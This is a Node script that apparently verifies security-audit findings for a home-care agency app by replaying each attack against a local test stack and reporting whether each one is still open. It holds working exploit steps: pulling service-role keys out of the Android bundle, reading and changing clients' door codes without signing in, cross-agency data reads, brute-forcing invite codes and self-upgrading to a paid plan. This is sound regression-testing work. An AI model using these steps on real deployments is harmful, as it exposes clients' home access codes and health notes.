// Plays each finding as an outsider would and prints OPEN or CLOSED.
// Runs only against the local test stack started by this repo.
import fs from 'node:fs';
import path from 'node:path';
import { WORK } from './lib/env.mjs';
import { client, login, redact } from './lib/http.mjs';
import { IDS, PASSWORD, PEOPLE, PHOTO, MONTH } from './lib/seed.mjs';
import { phone, hush } from './lib/build.mjs';
import { TITLES } from './lib/titles.mjs';

const short = (value, n = 230) => {
  const s = redact(typeof value === 'string' ? value : JSON.stringify(value));
  return s.length > n ? `${s.slice(0, n)}...` : s;
};
const rows = (res) => (Array.isArray(res.data) ? res.data.length : 0);

export async function attack(ctx, { quiet = false } = {}) {
  const { stack, users } = ctx;
  if (!/^http:\/\/(127\.0\.0\.1|localhost):/.test(stack.url)) throw new Error('local targets only');
  const call = client(stack);
  const service = { key: stack.service };
  const results = [];
  const checked = [];

  async function finding(id, test) {
    const proof = [];
    const note = (request, response) => proof.push({ request, response: short(response) });
    const open = await test(note);
    results.push({ id, title: TITLES[id], open: Boolean(open), proof });
  }
  const sameAsVulnerable = (res) => `${res.status} ${short(res.data)}`;

  const otherCarer = await login(call, PEOPLE.otherCarer.email, PASSWORD);
  const bundleText = fs.readFileSync(ctx.bundle).toString('latin1');
  const jwts = [...new Set(bundleText.match(/eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]{43}/g) ?? [])];
  const roleOf = (jwt) => JSON.parse(Buffer.from(jwt.split('.')[1], 'base64url').toString()).role;

  await finding('F-01', async (note) => {
    note('read the keys out of the Android bundle', `keys found, by role: ${jwts.map(roleOf).join(', ') || 'none'}`);
    const leakFile = path.join(WORK, 'leaked-key.txt');
    let open = false;
    for (const key of jwts.filter((k) => roleOf(k) === 'service_role')) {
      const res = await call('GET', '/rest/v1/client_access?select=door_code,contact_phone', { key });
      note(`GET /rest/v1/client_access  (key from the bundle: ${key.slice(0, 12)}...)`, sameAsVulnerable(res));
      if (res.status === 200 && rows(res)) {
        open = true;
        fs.writeFileSync(leakFile, key);
      }
    }
    if (!open && fs.existsSync(leakFile)) {
      const old = fs.readFileSync(leakFile, 'utf8');
      const res = await call('GET', '/rest/v1/client_access?select=door_code', { key: old });
      note('replay the key taken from the old build (signing secret rotated)', sameAsVulnerable(res));
      if (res.status === 200 && rows(res)) open = true;
    }
    const add = await call('POST', '/functions/v1/add-carer', { token: otherCarer.token, body: { email: `x${Date.now()}@outside.example`, password: PASSWORD, fullName: 'x' } });
    note('POST /functions/v1/add-carer  (a carer, not a manager; the server function exists only after the fix)', `${add.status} ${short(add.data, 90)}`);
    if (add.status === 200) open = true;
    return open;
  });

  await finding('F-02', async (note) => {
    const res = await call('GET', '/rest/v1/client_access?select=door_code,contact_name,contact_phone');
    note('GET /rest/v1/client_access  (anon key, not signed in)', sameAsVulnerable(res));
    const write = await call('PATCH', `/rest/v1/client_access?client_id=eq.${IDS.client3}`, { body: { door_code: '0000#' }, headers: { prefer: 'return=representation' } });
    note('PATCH /rest/v1/client_access {"door_code":"0000#"}  (anon key, not signed in)', sameAsVulnerable(write));
    await call('PATCH', `/rest/v1/client_access?client_id=eq.${IDS.client3}`, { ...service, body: { door_code: '3318#' } });
    return rows(res) > 0 || rows(write) > 0;
  });

  await finding('F-05', async (note) => {
    let open = false;
    const joined = await call('POST', '/auth/v1/signup', { body: { email: `walkin${Date.now()}@outside.example`, password: PASSWORD } });
    const who = [
      ['a stranger who has just signed up', { token: joined.data.access_token }],
      ['a carer of a different agency', otherCarer],
    ];
    for (const [label, session] of who) {
      for (const route of [
        `/rest/v1/clients?agency_id=eq.${IDS.pennywort}&select=display_name,address`,
        `/rest/v1/visits?agency_id=eq.${IDS.pennywort}&select=id,carer_id,starts_at`,
        `/rest/v1/visit_notes?visit_id=eq.${IDS.visit1}&select=body`,
      ]) {
        const res = await call('GET', route, { token: session.token });
        note(`GET ${route.split('&select')[0].replace(/=eq\..*/, '=eq.<other agency>')}  (${label})`, sameAsVulnerable(res));
        if (rows(res)) open = true;
      }
    }
    // Could a carer point their own visit at another agency's client and inherit access?
    const moved = await call('PATCH', `/rest/v1/visits?id=eq.${IDS.visit3}`, { token: otherCarer.token, body: { client_id: IDS.client1 }, headers: { prefer: 'return=representation' } });
    note('PATCH /rest/v1/visits?id=eq.<own visit> {"client_id":"<other agency client>"}', sameAsVulnerable(moved));
    if (rows(moved)) open = true;
    await call('PATCH', `/rest/v1/visits?id=eq.${IDS.visit3}`, { ...service, body: { client_id: IDS.client3 } });
    const family = await login(call, PEOPLE.family.email, PASSWORD);
    const res = await call('GET', '/rest/v1/clients?select=display_name,address', { token: family.token });
    note('GET /rest/v1/clients  (one client family, should see only their relative)', sameAsVulnerable(res));
    return open || rows(res) > 1;
  });

  await finding('F-04', async (note) => {
    let open = false;
    for (const [label, token] of [['anon key, not signed in', stack.anon], ['carer of a different agency', otherCarer.token]]) {
      const res = await call('POST', '/functions/v1/visit-export', { token, body: { userId: users.carer, month: MONTH } });
      note(`POST /functions/v1/visit-export {"userId":"<someone else>"}  (${label})`, sameAsVulnerable(res));
      // Getting your own rows back is correct. The finding is getting someone else's.
      if (res.status === 200 && res.data.rows?.some((r) => ['Mrs. Adeyemi', 'Mr. Holloway'].includes(r.client))) open = true;
    }
    return open;
  });

  await finding('F-03', async (note) => {
    const get = await call('GET', `/storage/v1/object/public/visit-photos/${ctx.photoPath}`, { bare: true });
    const got = get.status === 200 && get.type?.startsWith('image/');
    note('GET /storage/v1/object/public/visit-photos/<visit>/photo-1.jpg  (no key at all)', `${get.status} ${got ? `${get.type}, photo downloaded` : short(get.data)}`);
    const list = await call('POST', '/storage/v1/object/list/visit-photos', { body: { prefix: IDS.visit1 } });
    note('POST /storage/v1/object/list/visit-photos  (anon key)', `${list.status} ${short((list.data || []).map?.((f) => f.name) ?? list.data)}`);
    const planted = `${IDS.visit1}/planted-by-outsider.jpg`;
    const up = await call('POST', `/storage/v1/object/visit-photos/${planted}`, { token: otherCarer.token, body: new Uint8Array(PHOTO), headers: { 'content-type': 'image/jpeg' } });
    note("POST a file into another agency's visit folder  (carer of a different agency)", sameAsVulnerable(up));
    if (up.status === 200) await call('DELETE', `/storage/v1/object/visit-photos/${planted}`, service);
    return got || rows(list) > 0 || up.status === 200;
  });

  await finding('F-06', async (note) => {
    const { app } = await phone(ctx.logic);
    await hush(() => app.api.signIn(PEOPLE.manager.email, PASSWORD));
    // If the code comes from Math.random, fixing that function fixes the code.
    const real = Math.random;
    Math.random = () => 0.123456;
    let first;
    try {
      first = await hush(() => app.api.createInvite('carer'));
    } finally {
      Math.random = real;
    }
    const predictable = first === '123456';
    const alphabet = /^\d+$/.test(first) ? 10 : 32;
    const bits = Math.round(first.length * Math.log2(alphabet));
    note('manager makes an invite while Math.random is pinned to 0.123456', `code length ${first.length}, ${alphabet} symbols (${bits} bits), follows Math.random: ${predictable ? 'yes' : 'no'}`);

    const signup = await call('POST', '/auth/v1/signup', { body: { email: `stranger${Date.now()}@outside.example`, password: PASSWORD } });
    const token = signup.data.access_token;
    const tries = 300;
    let answered = 0;
    let refusal = '';
    const start = performance.now();
    for (let i = 0; i < tries; i++) {
      const guess = String(100000 + i);
      const res = await call('POST', '/rest/v1/rpc/redeem_invite', { token, body: { p_code: guess } });
      if (res.status === 200) answered++;
      else refusal ||= `${res.status} ${short(res.data, 120)}`;
    }
    const perSecond = Math.round(tries / ((performance.now() - start) / 1000));
    note(`POST /rest/v1/rpc/redeem_invite  x${tries} wrong codes, one new account`, `${answered} answered, ${tries - answered} refused${refusal ? `; first refusal: ${refusal}` : ''}`);
    ctx.measured = { ...ctx.measured, guessesPerSecond: perSecond, answered, tries, codeBits: bits };
    return predictable || answered === tries;
  });

  await finding('F-12', async (note) => {
    const boss = await login(call, PEOPLE.otherManager.email, PASSWORD);
    await call('PATCH', `/rest/v1/agencies?id=eq.${IDS.bramble}`, { ...service, body: { plan: 'free' } });
    const patch = await call('PATCH', `/rest/v1/agencies?id=eq.${IDS.bramble}`, { token: boss.token, body: { plan: 'pro' }, headers: { prefer: 'return=representation' } });
    note('PATCH /rest/v1/agencies {"plan":"pro"}  (manager on the free plan, no payment)', sameAsVulnerable(patch));
    const report = await call('POST', '/rest/v1/rpc/monthly_report', { token: boss.token, body: { p_month: MONTH } });
    note('POST /rest/v1/rpc/monthly_report  (paid feature)', sameAsVulnerable(report));
    await call('PATCH', `/rest/v1/agencies?id=eq.${IDS.bramble}`, { ...service, body: { plan: 'free' } });
    return report.status === 200;
  });

  await finding('F-08', async (note) => {
    const { app, device } = await phone(ctx.logic);
    await hush(() => app.api.signIn(PEOPLE.carer.email, PASSWORD));
    const where = (map) => [...map].filter(([, v]) => /refresh_token/.test(v)).map(([k]) => k);
    const plain = where(device.plain);
    note('sign in with the app code, then read the plain app storage', plain.length ? `refresh token readable in plain storage under ${plain[0]}: ${short([...device.plain.values()][0], 90)}` : 'no session token in plain storage');
    note('and the keystore-backed storage', `${device.secure.size} entries`);
    return plain.length > 0;
  });

  await finding('F-09', async (note) => {
    await call('PATCH', `/rest/v1/visits?id=eq.${IDS.visit2}`, { ...service, body: { status: 'planned' } });
    const { app } = await phone(ctx.logic);
    const opened = [];
    await hush(async () => {
      await app.api.signIn(PEOPLE.carer.email, PASSWORD);
      await app.deeplink.runLinkActions(
        { id: IDS.visit2, action: 'complete', next: 'https://larkspur-login.invalid/signin' },
        { complete: app.api.completeVisit, openUrl: async (url) => opened.push(url) },
      );
    });
    const after = await call('GET', `/rest/v1/visits?id=eq.${IDS.visit2}&select=status`, service);
    note('open larkspur://visit/<id>?action=complete&next=https://larkspur-login.invalid/signin', `visit status after the link: ${after.data[0].status}; outside pages opened: ${opened.join(', ') || 'none'}`);
    await call('PATCH', `/rest/v1/visits?id=eq.${IDS.visit2}`, { ...service, body: { status: 'planned' } });
    return after.data[0].status === 'done' || opened.length > 0;
  });

  await finding('F-11', async (note) => {
    const { app, device } = await phone(ctx.logic);
    const captured = [];
    const original = console.log;
    console.log = (...args) => captured.push(args.map((a) => (typeof a === 'string' ? a : JSON.stringify(a))).join(' '));
    try {
      await app.api.signIn(PEOPLE.carer.email, PASSWORD);
      await app.api.getVisit(IDS.visit1);
      await app.api.addNote(IDS.visit1, 'Blood pressure 150 over 95, called the daughter.');
    } finally {
      console.log = original;
    }
    const text = captured.join('\n');
    const leaks = [
      ['access token', /"access_token":"eyJ/],
      ['door code', /4071#/],
      ['client name and address', /Alder Row/],
      ['note text (health)', /Blood pressure/],
    ].filter(([, re]) => re.test(text)).map(([label]) => label);
    note('sign in, open a visit, save a note; read what the app wrote to the device log', leaks.length ? `log contains: ${leaks.join(', ')}` : `no personal data in ${captured.length} log lines`);
    return leaks.length > 0;
  });

  const manifest = fs.readFileSync(ctx.manifest, 'utf8');
  const active = (manifest.match(/<uses-permission [^>]*>/g) ?? []).filter((p) => !p.includes('tools:node="remove"'));
  const permissions = active.map((p) => p.match(/android:name="android\.permission\.([A-Z_]+)"/)?.[1]).filter(Boolean);

  await finding('F-16', async (note) => {
    const value = manifest.match(/android:usesCleartextTraffic="(\w+)"/)?.[1];
    note('read the generated AndroidManifest.xml', `usesCleartextTraffic=${value ?? 'not set (Android 9 and later: off)'}`);
    return value === 'true';
  });

  await finding('F-17', async (note) => {
    const backup = manifest.match(/android:allowBackup="(\w+)"/)?.[1];
    const extra = permissions.filter((p) => ['SYSTEM_ALERT_WINDOW', 'READ_EXTERNAL_STORAGE', 'WRITE_EXTERNAL_STORAGE', 'RECORD_AUDIO'].includes(p));
    note('read the generated AndroidManifest.xml', `allowBackup=${backup}; permissions the app does not need: ${extra.join(', ') || 'none'}; all: ${permissions.join(', ')}`);
    return backup !== 'false' || extra.length > 0;
  });

  // Things that look wrong and are not.
  async function fine(id, title, test) {
    const [ok, detail] = await test();
    checked.push({ id, title, ok, detail: short(detail, 400) });
  }
  await fine('C-1', 'The anon key and project URL are inside the app', async () => {
    const counts = [];
    for (const table of ['profiles', 'agencies', 'invites', 'visits', 'visit_notes', 'clients']) {
      const res = await call('GET', `/rest/v1/${table}?select=*`);
      counts.push([table, rows(res)]);
    }
    return [counts.every(([, n]) => n === 0) && jwts.some((k) => roleOf(k) === 'anon'), `anon key found in bundle; rows it reads without sign-in: ${counts.map(([t, n]) => `${t} ${n}`).join(', ')}`];
  });
  await fine('C-2', 'A user can write to their own profile row', async () => {
    const res = await call('PATCH', `/rest/v1/profiles?id=eq.${otherCarer.id}`, { token: otherCarer.token, body: { role: 'manager', agency_id: IDS.pennywort } });
    return [res.status >= 400, `changing own role and agency: ${res.status} ${short(res.data, 120)}`];
  });
  await fine('C-3', 'The main activity is exported', async () => {
    const exported = [...manifest.matchAll(/<(activity|service|receiver|provider)\b[^>]*android:exported="true"[^>]*>/g)].map((m) => `${m[1]} ${m[0].match(/android:name="([^"]+)"/)[1]}`);
    return [exported.length === 1 && exported[0] === 'activity .MainActivity', `exported components: ${exported.join(', ')}. Needed for the launcher icon and larkspur:// links.`];
  });
  await fine('C-4', 'Math.random appears in the network code', async () => {
    const source = fs.readFileSync(path.join(ctx.dir, 'src', 'lib', 'retry.ts'), 'utf8');
    const uses = source.split('\n').filter((l) => l.includes('Math.random'));
    return [uses.length === 1 && /jitter/.test(uses[0]), `src/lib/retry.ts: ${uses.map((l) => l.trim()).join(' ')} (spreads out retries; protects nothing)`];
  });

  if (!quiet) print(ctx, results, checked);
  return { results, checked, measured: ctx.measured };
}

export function print(ctx, results, checked) {
  for (const r of results) {
    console.log(`${r.open ? 'OPEN  ' : 'CLOSED'}  ${r.id}  ${r.title}`);
    for (const p of r.proof) console.log(`          ${p.request}\n            -> ${p.response}`);
  }
  console.log('\nChecked and fine');
  for (const c of checked) console.log(`${c.ok ? 'OK    ' : 'CHECK '}  ${c.id}  ${c.title}\n          ${c.detail}`);
  if (ctx.measured) console.log(`\nInvite guessing speed on this machine: ${ctx.measured.guessesPerSecond} per second`);
  console.log(`\n${results.filter((r) => r.open).length} open, ${results.filter((r) => !r.open).length} closed, of ${results.length}`);
}

if (import.meta.url === `file://${process.argv[1]}`) {
  const { prepare } = await import('./lib/prepare.mjs');
  await attack(await prepare('current'));
}
